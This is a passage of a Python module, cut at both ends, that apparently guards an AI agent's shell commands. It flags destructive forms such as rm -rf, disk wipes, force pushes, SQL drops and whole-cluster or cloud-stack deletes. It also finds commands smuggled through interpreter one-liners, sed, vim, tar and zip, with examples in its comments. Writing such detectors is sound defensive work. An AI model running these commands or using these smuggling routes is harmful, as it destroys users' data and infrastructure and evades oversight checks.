# A mere mention (print('curl ...')) names none of them.
_CARRIED_API = (
    r"(?:os\.system|os\.execute|io\.popen|shell_exec|passthru|"
    r"proc_open|popen\w*|capture\w*|getstatusoutput|getoutput|"
    r"system|Popen|check_call|check_output|call|run|"
    r"exec(?:Sync|FileSync|File|l|v|le|ve|lp|vp|lpe|vpe)?|"
    r"spawn\w*)")


def _carried_command_strings(cmd: str, args: list[str],
                             stage: str) -> list[str]:
    """Command strings a non-shell tool runs on the caller's behalf.

    Interpreter one-liners (`perl -e 'system("curl ...")'`,
    `awk 'BEGIN{system("...")}'`), sed's execute command, an
    editor's shell escape, and archive tools' command options
    (`tar --to-command=...`) all run the literal they carry, so
    it is judged as a command in its own right. A script-file
    argument is not analyzed (documented limit)."""
    carried: list[str] = []
    if cmd in _INTERPRETERS or cmd in ("awk", "gawk", "mawk", "lua"):
        code = cmd in ("awk", "gawk", "mawk") or any(
            f in args for f in ("-c", "-e", "--eval")) or (
            cmd == "php" and "-r" in args) or (
            cmd == "deno"
            and _subcommand_args(cmd, args)[:1] == ["eval"])
        if code:
            for m in re.finditer(
                    r"(?<![A-Za-z_])" + _CARRIED_API +
                    r"\s*\(?\s*(['\"])((?:(?!\1).)*)\1", stage):
                carried.append(m.group(2))
            for m in re.finditer(
                    _CARRIED_API + r"\s*\(\s*\[([^\]]*)\]", stage):
                items = re.findall(r"['\"]([^'\"]*)['\"]",
                                   m.group(1))
                if items:
                    carried.append(" ".join(items))
            # Tuple/argv form: system("curl", "-d", ...),
            # os.execl("/bin/rm", "rm", "-rf", "/").
            for m in re.finditer(
                    _CARRIED_API +
                    r"\s*\(\s*((?:['\"][^'\"]*['\"]\s*,\s*)+"
                    r"['\"][^'\"]*['\"])", stage):
                items = re.findall(r"['\"]([^'\"]*)['\"]",
                                   m.group(1))
                if len(items) > 1:
                    carried.append(" ".join(items))
            # Ruby %x{...} and perl qx{...}/qx(...) run theirs.
            for m in re.finditer(
                    r"(?:%x|qx)(?:\{([^}]*)\}|\(([^)]*)\)|"
                    r"\[([^\]]*)\]|<([^>]*)>)", stage):
                carried.append(next(
                    g for g in m.groups() if g is not None))
            if cmd in ("awk", "gawk", "mawk"):
                # print ... | "cmd" and "cmd" | getline run cmd.
                for m in re.finditer(
                        r"\|\s*(['\"])((?:(?!\1).)*)\1", stage):
                    carried.append(m.group(2))
                for m in re.finditer(
                        r"(['\"])((?:(?!\1).)*)\1\s*\|\s*getline",
                        stage):
                    carried.append(m.group(2))
    if cmd == "sed":
        scripts = []
        i = 0
        while i < len(args):
            arg = args[i]
            if arg in ("-e", "--expression") and i + 1 < len(args):
                scripts.append(args[i + 1])
                i += 1
            elif arg.startswith("--expression="):
                scripts.append(arg.split("=", 1)[1])
            elif re.fullmatch(r"-[A-Za-z]*e", arg) \
                    and i + 1 < len(args):
                scripts.append(args[i + 1])
                i += 1
            elif not arg.startswith("-") and not scripts:
                scripts.append(arg)  # first positional is script
            i += 1
        for script in scripts:
            for part in re.split(r"[;\n]", script):
                part = part.strip()
                # `1e curl ...`, `$e ...`, `/re/e ...` execute.
                m = re.match(
                    r"(?:\d+|\$|/[^/]*/)?"
                    r"(?:,(?:\d+|\$|/[^/]*/))?\s*e\s+(.+)$", part)
                if m:
                    carried.append(m.group(1))
                    continue
                # `s/pat/repl/e` executes the replacement.
                m = re.match(
                    r"(?:\d+|\$|/[^/]*/)?"
                    r"(?:,(?:\d+|\$|/[^/]*/))?\s*s(.)(.*?)\1(.*?)\1"
                    r"([a-z]*)$", part)
                if m and "e" in m.group(4):
                    carried.append(m.group(3))
    if cmd in ("vim", "nvim", "vi", "ex", "view"):
        i = 0
        while i < len(args):
            arg = args[i]
            value = ""
            if arg in ("-c", "--cmd") and i + 1 < len(args):
                value = args[i + 1]
                i += 1
            elif arg.startswith("--cmd="):
                value = arg.split("=", 1)[1]
            elif arg.startswith("+") and len(arg) > 1:
                value = arg[1:]
            value = value.strip().lstrip(":")
            if value.startswith("!"):
                carried.append(value[1:])
            elif re.match(r"(?:terminal|term)\s+", value):
                carried.append(re.sub(
                    r"^(?:terminal|term)\s+", "", value))
            i += 1
    if cmd == "emacs":
        for arg in args:
            if "shell-command" in arg:
                # (shell-command "cmd"), and the command string
                # of start-process-shell-command after its name.
                carried.extend(re.findall(
                    r"['\"]([^'\"]*)['\"]", arg))
    if cmd == "tar":
        i = 0
        while i < len(args):
            arg = args[i]
            for flag in ("--to-command", "--use-compress-program",
                         "--info-script", "--new-volume-script"):
                if arg == flag and i + 1 < len(args):
                    carried.append(args[i + 1])
                    i += 1
                elif arg.startswith(flag + "="):
                    carried.append(arg.split("=", 1)[1])
            if arg.startswith("--checkpoint-action=exec="):
                carried.append(arg.split("exec=", 1)[1])
            elif arg == "-I" and i + 1 < len(args):
                carried.append(args[i + 1])
                i += 1
            i += 1
    if cmd == "zip":
        i = 0
        while i < len(args):
            arg = args[i]
            if arg == "-TT" and i + 1 < len(args):
                carried.append(args[i + 1])
                i += 1
            elif arg.startswith("-TT") and len(arg) > 3:
                carried.append(arg[3:])
            i += 1
    return [c for c in carried if c.strip()]


def _stage_hits(stage: str, depth: int) -> list[str]:
    hits: list[str] = []
    tokens = _tokens(stage)
    if not tokens:
        return hits
    cmd, args = _command_and_args(tokens)
    short, longs = _short_flags(args)

    if cmd == "rm" and _rm_hit(args):
        hits.append("recursive_force_delete")
    # mke2fs/mkdosfs/mkntfs/mkswap are the mkfs spellings the
    # mkfs prefix misses; each writes a fresh filesystem (or
    # swap signature) over the device. The -n dry-run forms
    # of mke2fs and mkntfs write nothing and stay allowed.
    if cmd.startswith("mkfs") or cmd == "newfs" \
            or cmd.startswith("newfs_") \
            or cmd in ("wipefs", "blkdiscard", "shred",
                       "mkdosfs", "mkswap") \
            or (cmd in ("mke2fs", "mkntfs") and "n" not in short):
        hits.append("disk_wipe")
    if cmd == "dd" and re.search(r"\bof\s*=\s*/dev/", stage):
        hits.append("disk_wipe")
    if cmd in ("shutdown", "reboot", "halt", "poweroff"):
        hits.append("shutdown")
    if cmd == "systemctl" and any(
            a in ("poweroff", "reboot", "halt", "kexec") for a in args):
        hits.append("shutdown")
    if cmd in ("init", "telinit") and any(a in ("0", "6") for a in args):
        hits.append("shutdown")
    if cmd == "find":
        paths = _targets(args)
        if "-delete" in args and any(
                p in _SYSTEM_ROOTS or p.startswith(("/", "../"))
                for p in paths):
            hits.append("find_delete")
        # Search roots are the leading path arguments, before the
        # first predicate. `find /etc -exec rm {} +` needs no -rf:
        # find itself walks the tree and rm takes every file in it.
        roots = []
        for a in args:
            if a.startswith(("-", "(", "!")):
                break
            roots.append(a)
        dangerous_root = any(
            p in _SYSTEM_ROOTS or p.startswith(
                ("/etc/", "/usr/", "/boot/", "/bin/", "/sbin/",
                 "/lib/", "/lib64/", "../"))
            for p in roots)
        for flag in ("-exec", "-execdir", "-ok", "-okdir"):
            if flag in args:
                rest = args[args.index(flag) + 1:]
                inner = rest[0].rsplit("/", 1)[-1] if rest else ""
                if any(ch in inner for ch in "*?["):
                    inner = _resolve_glob_command(inner) or inner
                if rest and inner == "rm" and _rm_hit(rest[1:]):
                    hits.append("recursive_force_delete")
                if rest and inner in ("rm", "shred") \
                        and dangerous_root:
                    hits.append("find_delete")
    if cmd == "chmod" and ("R" in short or "recursive" in longs):
        tgts = _targets(args)
        if any(t in ("777", "0777", "a+rwx", "ugo+rwx") for t in tgts) \
                and any(t in _SYSTEM_ROOTS for t in tgts):
            hits.append("chmod_recursive_world_writable")
        # The mirror image: recursive 000 on a system root or a
        # home directory locks every account out of the tree,
        # the same blast radius as 777 with the sign flipped.
        # Scoped forms stay allowed: 000 on a project directory
        # or one private folder is ordinary hardening.
        if any(t in ("000", "0", "a-rwx", "ugo-rwx", "a=", "=")
               for t in tgts) and any(
                t in _SYSTEM_ROOTS or t == "/home"
                or re.fullmatch(r"/home/[^/]+/?", t) for t in tgts):
            hits.append("chmod_recursive_lockout")
    if cmd == "chown" and ("R" in short or "recursive" in longs) \
            and any(t in _SYSTEM_ROOTS for t in _targets(args)):
        hits.append("chown_recursive_system")
    if cmd == "truncate" and any(
            t.startswith(("/etc/", "/usr/", "/boot/", "/bin/", "/sbin/"))
            for t in _targets(args)):
        hits.append("truncate_system_file")
    git_sub = _subcommand_args(cmd, args) if cmd == "git" else []
    if git_sub and git_sub[0] == "push":
        # A `+` refspec forces without --force, with or without a
        # colon (`+main`, `+HEAD:main`); a `:branch` refspec and
        # --delete remove the remote branch. Global options
        # (`git -C repo push -f`) hide none of it.
        push_short, _ = _short_flags(git_sub)
        if "--force" in git_sub or "f" in push_short or any(
                a.startswith("+") and len(a) > 1 for a in git_sub):
            hits.append("git_force_push")
        if "--delete" in git_sub or "d" in push_short or any(
                a.startswith(":") and len(a) > 1 for a in git_sub):
            hits.append("git_remote_branch_delete")
    if cmd in _SQL_CLIENTS and _SQL_DROP_RE.search(stage):
        hits.append("sql_drop")
    if cmd in _SQL_CLIENTS and _sql_wipe(stage):
        hits.append("sql_wipe")
    # Infrastructure destroy: the whole-stack / whole-namespace /
    # whole-bucket forms an agent reaches for, not scoped deletes.
    # A single pod, a single object key, terraform plan (even
    # -destroy, which only plans), and dry-run forms stay allowed.
    sub = _subcommand_args(cmd, args)
    dry_run = any(a == "--dry-run" or a.startswith("--dry-run=")
                  or a == "--dryrun" for a in args)
    if cmd == "gsutil" and sub and sub[0] in args:
        # gsutil's global -n is its dry run; kubectl's -n is a
        # namespace and must not exempt a delete.
        dry_run = dry_run or "-n" in args[:args.index(sub[0])]
    if cmd in ("terraform", "tofu", "pulumi") and (
            sub[:1] == ["destroy"]
            or (sub[:1] == ["apply"] and "-destroy" in sub)):
        hits.append("infra_destroy")
    if cmd in ("kubectl", "oc") and sub[:1] == ["delete"] \
            and not dry_run:
        kinds = {a.split("/", 1)[0].split(".", 1)[0]
                 for a in _targets(sub[1:])}
        # Namespace and --all wipe a scope; pv/pvc delete the
        # data itself and a crd delete cascades to every
        # instance of the kind cluster-wide. An OpenShift
        # project is a namespace under its other name.
        if kinds & {"namespace", "namespaces", "ns",
                    "pv", "persistentvolume", "persistentvolumes",
                    "pvc", "persistentvolumeclaim",
                    "persistentvolumeclaims",
                    "crd", "customresourcedefinition",
                    "customresourcedefinitions",
                    # A Cluster API Cluster delete tears down
                    # the workload cluster's infrastructure.
                    "cluster", "clusters",
                    # A Flux Kustomization delete with prune
                    # garbage-collects the whole managed
                    # inventory, and a HelmRelease delete
                    # uninstalls the release; both bypass
                    # the gated flux delete CLI forms. The
                    # kustomize.config.k8s.io Kustomization
                    # is a local build config, not a cluster
                    # resource, so the kind name in a
                    # kubectl delete is the Flux CR.
                    "kustomization", "kustomizations",
                    "helmrelease", "helmreleases"} \
                or (cmd == "oc"
                    and kinds & {"project", "projects"}) \
                or "--all" in sub:
            hits.append("infra_destroy")
    if cmd == "aws" and not dry_run and (
            (sub[:2] == ["s3", "rm"] and "--recursive" in sub)
            or (sub[:2] == ["s3", "rb"] and "--force" in sub)
            or sub[:2] == ["s3api", "delete-bucket"]
            or sub[:2] == ["s3api", "delete-objects"]
            or sub[:2] == ["ec2", "terminate-instances"]
            or sub[:2] in (["rds", "delete-db-instance"],
                           ["rds", "delete-db-cluster"])):
        hits.append("infra_destroy")
    if cmd == "gsutil" and not dry_run and (
            (sub[:1] == ["rm"]
             and ("r" in short or "R" in short)
             and any(a.startswith("gs://") for a in sub))
            or sub[:1] == ["rb"]):
        hits.append("infra_destroy")
    if cmd == "gcloud" and (
            sub[:2] == ["projects", "delete"]
            or sub[:3] == ["sql", "instances", "delete"]
            or sub[:3] == ["compute", "instances", "delete"]):
        hits.append("infra_destroy")
    if cmd == "az" and sub[:2] in (
            ["group", "delete"], ["vm", "delete"]):
        hits.append("infra_destroy")
    # Whole-app / whole-repo / whole-package removal on the
    # platforms an agent deploys to: no undo on the far side,
    # unlike the scoped deletes (one release asset, one
    # deployment, a single package version) that stay allowed.
    if cmd == "gh" and sub[:2] == ["repo", "delete"]:
        hits.append("infra_destroy")
    if cmd == "helm" and sub[:1] in (["uninstall"], ["delete"]) \
            and not dry_run:
        hits.append("infra_destroy")
    # Ably CLI mirror of the app delete above:
    # ably apps delete permanently deletes an
    # app, the bare form deletes the currently
    # selected app, and --force only skips the
    # confirmation prompt, which is not a
    # safety boundary for an agent (official
    # Ably CLI docs). Apps list/create/update
    # stay allowed.
    if cmd == "ably" and sub[:2] == ["apps", "delete"]:
        hits.append("infra_destroy")
    if cmd in ("fly", "flyctl") and sub[:2] == ["apps", "destroy"]:
        hits.append("infra_destroy")
    if cmd == "heroku" and sub[:1] in (
            ["apps:destroy"], ["destroy"]):
        hits.append("infra_destroy")
    if cmd == "vercel" and sub[:1] in (["remove"], ["rm"]):
        hits.append("infra_destroy")
    if cmd == "netlify" and sub[:1] == ["sites:delete"]:
        hits.append("infra_destroy")
    # Twilio CLI mirror of the subaccount close above:
    # api:core:accounts:update --status closed is the
    # permanent close; suspended/active stay allowed.
    if cmd == "twilio" \
            and sub[:1] == ["api:core:accounts:update"] \
            and any(a.lower() == "--status=closed"
                    or (a.lower() == "--status"
                        and i + 1 < len(sub)
                        and sub[i + 1].lower() == "closed")
                    for i, a in enumerate(sub)):
        hits.append("infra_destroy")
    # Salesforce sandbox teardown: sf org delete sandbox
    # (alias sf env delete sandbox) marks the sandbox,
    # which holds copied production data and config, for
    # deletion in the production org. Scratch orgs are
    # ephemeral by design and stay allowed, as do org
    # list/display/logout.
    if cmd == "sf" and sub[:3] in (
            ["org", "delete", "sandbox"],
            ["env", "delete", "sandbox"]):
        hits.append("infra_destroy")
    # Gumroad CLI mirror of the product delete above:
    # gumroad products delete <id> permanently deletes
    # the product. Disable/enable and list/show reads
    # stay allowed.
    if cmd == "gumroad" and sub[:2] == ["products",
                                       "delete"]:
        hits.append("infra_destroy")
    if cmd == "npm" and sub[:1] == ["unpublish"] and (
            "--force" in sub or any(
                not re.search(r"[^@/]@[^/]+$", t)
                for t in _targets(sub[1:]))):
        hits.append("infra_destroy")
    # Whole-cluster / whole-stack / whole-server deletion: the
    # resource every workload sits on, not a scoped delete inside
    # it. List/show/describe forms of the same tools stay allowed,
    # as do terraform workspace list/select and pulumi stack ls.
    if cmd in ("eksctl", "kind") and sub[:2] == ["delete", "cluster"]:
        hits.append("infra_destroy")
    # Node-pool deletion is the same shape one level down:
    # every node in the pool is drained and terminated, its
    # workloads evicted, and node-local data gone, with no
    # undo on the far side. Scoped forms stay allowed:
    # get/describe/show reads, scaling a pool (the pool
    # definition survives and can scale back), a kops
    # instancegroup delete without --yes (preview only,
    # like delete cluster), and openshift-install destroy
    # bootstrap (the temporary bootstrap node, removed as
    # a normal install step).
    if cmd == "eksctl" and sub[:2] == ["delete", "nodegroup"]:
        hits.append("infra_destroy")
    if cmd == "aws" and sub[:2] == ["eks", "delete-nodegroup"]:
        hits.append("infra_destroy")
    if cmd == "gcloud" and sub[:3] == [
            "container", "node-pools", "delete"]:
        hits.append("infra_destroy")
    if cmd == "az" and sub[:3] == ["aks", "nodepool", "delete"]:
        hits.append("infra_destroy")
    if cmd == "doctl" and sub[:4] in (
            ["kubernetes", "cluster", "node-pool", "delete"],
            ["k8s", "cluster", "node-pool", "delete"]):
        hits.append("infra_destroy")
    if cmd == "scw" and sub[:3] == ["k8s", "pool", "delete"]:
        hits.append("infra_destroy")
    if cmd == "linode-cli" and sub[:2] == ["lke", "pool-delete"]:
        hits.append("infra_destroy")
    if cmd == "vultr-cli" and sub[:3] == [
            "kubernetes", "node-pool", "delete"]:
        hits.append("infra_destroy")
    if cmd == "ibmcloud" and sub[:3] in (
            ["ks", "worker-pool", "rm"],
            ["oc", "worker-pool", "rm"]):
        hits.append("infra_destroy")
    if cmd == "oci" and sub[:3] == ["ce", "node-pool", "delete"]:
        hits.append("infra_destroy")
    if cmd == "kops" and sub[:2] == ["delete", "instancegroup"] \
            and ("--yes" in sub or "-y" in sub):
        hits.append("infra_destroy")
    if cmd == "minikube" and sub[:1] == ["delete"]:
        hits.append("infra_destroy")
    if cmd == "k3d" and sub[:2] in (
            ["cluster", "delete"], ["cluster", "rm"]):
        hits.append("infra_destroy")
    # k3d node delete --all removes every node (registries
    # included with -r), which is the whole cluster set;
    # one named node is a scoped removal and stays allowed.
    if cmd == "k3d" and sub[:2] == ["node", "delete"] and (
            "--all" in sub[2:] or any(
                a.startswith("-") and not a.startswith("--")
                and "a" in a[1:] for a in sub[2:])):
        hits.append("infra_destroy")
    # Whole-machine deletion on the local hypervisors and VM
    # managers: the guest and its disks, not a power action.
    # Stop/halt/shutdown forms stay allowed, as do virsh
    # destroy (force power-off only, the guest survives),
    # pool-destroy, one snapshot delete, and VBoxManage
    # unregistervm without --delete (files stay on disk).
    if cmd == "virsh" and sub[:1] in (
            ["undefine"], ["vol-delete"], ["pool-delete"]):
        hits.append("infra_destroy")
    if cmd in ("qm", "pct") and sub[:1] == ["destroy"]:
        hits.append("infra_destroy")
    if cmd in ("VBoxManage", "vboxmanage") \
            and sub[:1] == ["unregistervm"] \
            and "--delete" in sub:
        hits.append("infra_destroy")
    if cmd in ("prlctl", "tart", "limactl", "colima",
               "utmctl") and sub[:1] == ["delete"]:
        hits.append("infra_destroy")
    # limactl factory-reset wipes the instance disk back to a
    # fresh image (config kept, guest data gone, no undo);
    # snapshot delete and protect stay allowed.
    if cmd == "limactl" and sub[:1] == ["factory-reset"]:
        hits.append("infra_destroy")
    if cmd in ("orb", "orbctl") and sub[:1] in (
            ["delete"], ["reset"]):
        hits.append("infra_destroy")
    if cmd == "multipass" and sub[:1] in (
            ["delete"], ["purge"]):
        hits.append("infra_destroy")
    if cmd == "vagrant" and sub[:1] == ["destroy"]:
        hits.append("infra_destroy")
    # The vSphere and OpenNebula equivalents of the hypervisor
    # teardown above: govc vm.destroy powers off and deletes
    # the guest with its disks, object/pool destroy and
    # host.remove take out the inventory object, disk/volume
    # rm delete the storage, and snapshot.remove with a star
    # removes every snapshot (one named snapshot is routine,
    # as is vm.power -off, the virsh destroy shape). A single
    # datastore.rm object stays allowed, like one object key.
    # onevm terminate is the modern delete (graceful or
    # --hard, the VM is deleted either way, unlike a plain
    # poweroff) and recover --delete removes a stuck VM at
    # once; oneimage delete removes the image from its
    # datastore (snapshot-delete is one snapshot).
    if cmd == "govc" and (
            sub[:1] in (["vm.destroy"], ["object.destroy"],
                        ["pool.destroy"], ["host.remove"],
                        ["disk.rm"], ["volume.rm"])
            or (sub[:1] == ["snapshot.remove"]
                and "*" in sub[1:])):
        hits.append("infra_destroy")
    if cmd in ("onevm", "onehost") and sub[:1] == ["delete"]:
        hits.append("infra_destroy")
    if cmd == "onevm" and (sub[:1] == ["terminate"]
            or (sub[:1] == ["recover"]
                and "--delete" in sub[1:])):
        hits.append("infra_destroy")
    if cmd == "oneimage" and sub[:1] == ["delete"]:
        hits.append("infra_destroy")
    # Recursive HDFS delete: -rm -r/-R and the deprecated
    # -rmr walk the whole tree, and trash is off by default
    # (-skipTrash bypasses it where enabled). One named file,
    # recursive list/chmod, and uploads stay allowed.
    if cmd in ("hdfs", "hadoop") and sub[:1] in (["dfs"], ["fs"]):
        rest = sub[1:]
        if "-rmr" in rest or ("-rm" in rest and any(
                a in ("-r", "-R") or (
                    a.startswith("-") and len(a) <= 4
                    and set(a[1:]) <= {"r", "R", "f"}
                    and ("r" in a[1:] or "R" in a[1:]))
                for a in rest)):
            hits.append("infra_destroy")
    if cmd in ("podman", "docker") and sub[:2] in (
            ["machine", "rm"], ["machine", "remove"]):
        hits.append("infra_destroy")
    # podman machine reset stops and removes every machine
    # plus its config and disk images, not one named guest.
    if cmd == "podman" and sub[:2] == ["machine", "reset"]:
        hits.append("infra_destroy")
    # Docker Swarm teardown: stack rm (remove/down) takes
    # every service, network, and secret the stack owns,
    # service rm (remove) takes the whole service and all
    # its tasks, and swarm leave --force is the manager
    # form that can end the swarm itself. Reads, deploy,
    # scale, update --force (a restart), a plain worker
    # swarm leave, and one secret/config/node removal stay
    # allowed.
    if cmd == "docker" and (
            sub[:2] in (["stack", "rm"], ["stack", "remove"],
                        ["stack", "down"],
                        ["service", "rm"],
                        ["service", "remove"])
            or (sub[:2] == ["swarm", "leave"] and any(
                a == "--force" or (
                    a.startswith("-") and not a.startswith("--")
                    and "f" in a[1:]) for a in sub[2:]))):
        hits.append("infra_destroy")
    # Whole-history and whole-site wipes the tables above
    # miss: dagster run wipe eliminates all run history and
    # event logs and schedule wipe deletes the schedule
    # history (instance wipe is not a real command; info,
    # migrate, run list, and one run delete stay allowed),
    # hdfs/hadoop namenode -format replaces the NameNode
    # namespace metadata and can orphan every file in HDFS
    # (-metadataVersion and one dfs -rm stay allowed), wp
    # site delete drops the subsite tables (--keep-tables
    # keeps the data, archive/deactivate are reversible),
    # and pm2 delete/del all plus pm2 kill take every
    # managed process (one app delete, stop all, and
    # restart all stay allowed).
    if cmd == "dagster" and sub[:2] in (
            ["run", "wipe"], ["schedule", "wipe"]):
        hits.append("infra_destroy")
    # Bulk asset wipe with no asset key and no --select
    # eliminates every asset index in the event log; one
    # named asset or a --select stays allowed, as does
    # listing. dagster-daemon wipe clears all heartbeats.
    if cmd == "dagster" and sub[:2] == ["asset", "wipe"] \
            and not _targets(sub[2:]) and not any(
                a.startswith("--select") for a in sub[2:]):
        hits.append("infra_destroy")
    if cmd == "dagster-daemon" and sub[:1] == ["wipe"]:
        hits.append("infra_destroy")
    if cmd in ("hdfs", "hadoop") and sub[:1] == ["namenode"] \
            and "-format" in sub[1:]:
        hits.append("infra_destroy")
    if cmd == "wp" and sub[:2] == ["site", "delete"] \
            and "--keep-tables" not in sub:
        hits.append("infra_destroy")
    if cmd == "pm2" and (sub[:1] == ["kill"] or (
            sub[:1] in (["delete"], ["del"])
            and "all" in sub[1:])):
        hits.append("infra_destroy")
    if cmd == "talosctl" and sub[:1] == ["reset"]:
        hits.append("infra_destroy")
    # The IaC wrappers around the terraform destroy already
    # covered: terragrunt (single, run-all, and run --all
    # spellings) and cdktf. Plan/apply/deploy stay allowed.
    if cmd == "terragrunt" and (
            sub[:1] == ["destroy"]
            or sub[:2] == ["run-all", "destroy"]
            or (sub[:1] == ["run"] and "destroy" in sub)):
        hits.append("infra_destroy")
    if cmd == "cdktf" and sub[:1] == ["destroy"]:
        hits.append("infra_destroy")
    # Whole-topic/namespace/tenant deletion through Pulsar's
    # admin CLI and whole-queue/vhost deletion through
    # rabbitmqadmin, next to the kafka-topics and
    # rabbitmqctl forms already covered. One subscription
    # or exchange delete stays allowed.
    if cmd == "pulsar-admin" and sub[:2] in (
            ["topics", "delete"],
            ["topics", "delete-partitioned-topic"],
            ["namespaces", "delete"],
            ["tenants", "delete"],
            ["clusters", "delete"]):
        hits.append("infra_destroy")
    if cmd == "rabbitmqadmin" and sub[:2] in (
            ["delete", "queue"], ["delete", "vhost"]):
        hits.append("infra_destroy")
    # Whole-topic deletion through Redpanda's rpk, the same
    # shape as the kafka-topics and pulsar-admin forms above.
    # Topic create/list/describe stay allowed.
    if cmd == "rpk" and sub[:2] == ["topic", "delete"]:
        hits.append("infra_destroy")
    # ZooKeeper recursive znode deletion: deleteall (rmr in
    # older releases) removes a subtree in one command. One
    # named znode delete and ls/get reads stay allowed.
    if cmd in ("zkCli.sh", "zkCli") and sub[:1] in (
            ["deleteall"], ["rmr"]):
        hits.append("infra_destroy")
    if cmd in ("zookeeper-shell", "zookeeper-shell.sh") and (
            sub[:1] in (["deleteall"], ["rmr"])
            or sub[1:2] in (["deleteall"], ["rmr"])):
        hits.append("infra_destroy")
    # HBase shell wipes in the stage itself (herestring or
    # trailing args); the piped-stdin form is judged at the
    # pipeline level below, like mongosh.
    if cmd == "hbase" and "shell" in args \
            and _HBASE_WIPE_RE.search(stage):
        hits.append("infra_destroy")
    if cmd == "gcloud" and sub[:3] == [
            "container", "clusters", "delete"]:
        hits.append("infra_destroy")
    if cmd == "az" and sub[:2] == ["aks", "delete"]:
        hits.append("infra_destroy")
    if cmd == "aws" and sub[:2] in (
            ["eks", "delete-cluster"],
            ["cloudformation", "delete-stack"]):
        hits.append("infra_destroy")
    # IaC stack teardown remainders beside the delete-stack
    # form above: delete-stack-instances terminates the
    # stacks (and their resources) in every named account
    # and region unless --retain-stacks only detaches them
    # from the set, gcloud deployment-manager deployments
    # delete removes the deployment and all its resources
    # unless --delete-policy=abandon keeps them, and az
    # stack group/sub/mg delete with --action-on-unmanage
    # deleteAll/deleteResources deletes the managed
    # resources (deleteAll takes the managed resource
    # groups too). Detach/retain/abandon forms, the empty
    # delete-stack-set container delete, az deployment
    # delete (history record only), and reads stay allowed.
    if cmd == "aws" and sub[:2] == [
            "cloudformation", "delete-stack-instances"] \
            and "--retain-stacks" not in args:
        hits.append("infra_destroy")
    if cmd == "gcloud" and sub[:3] == [
            "deployment-manager", "deployments", "delete"] \
            and not any(
                a == "--delete-policy=abandon"
                or (a == "--delete-policy"
                    and args[i + 1:i + 2] == ["abandon"])
                for i, a in enumerate(args)):
        hits.append("infra_destroy")
    if cmd == "az" and sub[:1] == ["stack"] \
            and sub[1:2] in (["group"], ["sub"], ["mg"]) \
            and sub[2:3] == ["delete"] and any(
                a.lower() in (
                    "--action-on-unmanage=deleteall",
                    "--action-on-unmanage=deleteresources")
                or (a == "--action-on-unmanage"
                    and args[i + 1:i + 2]
                    and args[i + 1].lower() in (
                        "deleteall", "deleteresources"))
                for i, a in enumerate(args)):
        hits.append("infra_destroy")
    if cmd == "doctl" and sub[:3] == ["compute", "droplet", "delete"]:
        hits.append("infra_destroy")
    if cmd == "hcloud" and sub[:2] == ["server", "delete"]:
        hits.append("infra_destroy")
    if cmd == "openstack" and sub[:2] == ["server", "delete"]:
        hits.append("infra_destroy")
    if cmd == "linode-cli" and sub[:2] == ["linodes", "delete"]:
        hits.append("infra_destroy")
    if cmd == "vultr-cli" and sub[:2] == ["instance", "delete"]:
        hits.append("infra_destroy")
    if cmd == "pulumi" and sub[:2] == ["stack", "rm"]:
        hits.append("infra_destroy")
    if cmd in ("terraform", "tofu") and sub[:2] == [
            "workspace", "delete"]:
        hits.append("infra_destroy")
    # Whole-database reset/drop through the framework and
    # provider CLIs an agent reaches for instead of raw SQL:
    # the data is gone the same way, with no undo on the far
    # side. Migrate/status/info/upgrade forms stay allowed, as
    # does a one-step downgrade; only the to-base form, which
    # unwinds every migration, is gated. The wrappers these
    # tools are normally run through (bundle exec, npx,
    # python manage.py) do not hide the subcommand.
    db_cmd, db_sub = cmd, sub
    if cmd == "bundle" and sub[:1] == ["exec"] and len(sub) > 1:
        db_cmd = sub[1].rsplit("/", 1)[-1]
        db_sub = _subcommand_args(db_cmd, sub[2:])
    elif cmd in ("npx", "bunx") and sub:
        db_cmd = sub[0] if sub[0].startswith("@") \
            else sub[0].rsplit("/", 1)[-1]
        db_sub = _subcommand_args(
            db_cmd.split("@")[0], sub[1:])
    elif cmd in ("pnpm", "yarn") and sub:
        rest = sub[1:] if sub[:1] in (["exec"], ["dlx"]) else sub
        if rest:
            db_cmd = rest[0] if rest[0].startswith("@") \
                else rest[0].rsplit("/", 1)[-1]
            db_sub = _subcommand_args(
                db_cmd.split("@")[0], rest[1:])
    elif cmd == "php":
        for i, arg in enumerate(args):
            name = arg.rsplit("/", 1)[-1]
            if name in ("artisan", "craft", "magento"):
                db_cmd = name
                db_sub = args[i + 1:]
                break
            if name in ("wp-cli.phar", "wp.phar"):
                db_cmd = "wp"
                db_sub = _subcommand_args("wp", args[i + 1:])
                break
    elif cmd in ("wp-cli.phar", "wp.phar"):
        db_cmd = "wp"
        db_sub = _subcommand_args("wp", args)
    # A version pin on a package runner (npx prisma@latest)
    # names the same tool; a scoped name keeps its scope.
    if "@" in db_cmd and not db_cmd.startswith("@"):
        db_cmd = db_cmd.split("@", 1)[0]
    elif cmd in ("python", "python3"):
        for i, arg in enumerate(args):
            if arg.rsplit("/", 1)[-1] == "manage.py":
                db_cmd = "manage.py"
                db_sub = _subcommand_args(
                    "django-admin", args[i + 1:])
                break
    if cmd == "heroku" and sub[:1] == ["pg:reset"]:
        hits.append("infra_destroy")
    if db_cmd in ("rails", "rake") and (
            db_sub[:1] in (["db:drop"], ["db:reset"],
                           ["db:schema:load"], ["db:purge"],
                           ["db:truncate_all"],
                           ["db:seed:replant"],
                           ["db:migrate:reset"], ["db:setup"])
            or (db_sub[:1] == ["db:migrate"]
                and "VERSION=0" in db_sub)):
        hits.append("infra_destroy")
    # Keystone passes Prisma through as keystone prisma ...,
    # so the reset forms below hide one word deeper there.
    if db_cmd == "keystone" and db_sub[:1] == ["prisma"]:
        db_cmd = "prisma"
        db_sub = db_sub[1:]
    if db_cmd == "prisma" and db_sub[:2] == ["migrate", "reset"]:
        hits.append("infra_destroy")
    # prisma db push is the prototyping path migrate reset
    # guards: --force-reset resets the database before the
    # push and --accept-data-loss drops the columns and
    # tables the schema no longer names, warnings ignored.
    # A plain db push, which stops on a data-loss warning,
    # stays allowed.
    if db_cmd == "prisma" and db_sub[:2] == ["db", "push"] \
            and any(a in ("--force-reset", "--accept-data-loss")
                    or a.startswith(("--force-reset=",
                                     "--accept-data-loss="))
                    for a in db_sub[2:]):
        hits.append("infra_destroy")
    # Payload CMS migrate:fresh clears the database and
    # reruns every migration, migrate:refresh rolls back
    # every completed migration and reruns them, and
    # migrate:reset rolls back all of them; plain migrate,
    # migrate:create, migrate:down (latest batch), and
    # migrate:status stay allowed. Drizzle Kit push --force
    # auto-accepts every data-loss statement (dropped
    # tables/columns, truncates) with no prompt; a plain
    # push, which stops on the data-loss prompt, plus
    # generate/migrate/studio stay allowed.
    if db_cmd == "payload" and db_sub[:1] in (
            ["migrate:fresh"], ["migrate:refresh"],
            ["migrate:reset"]):
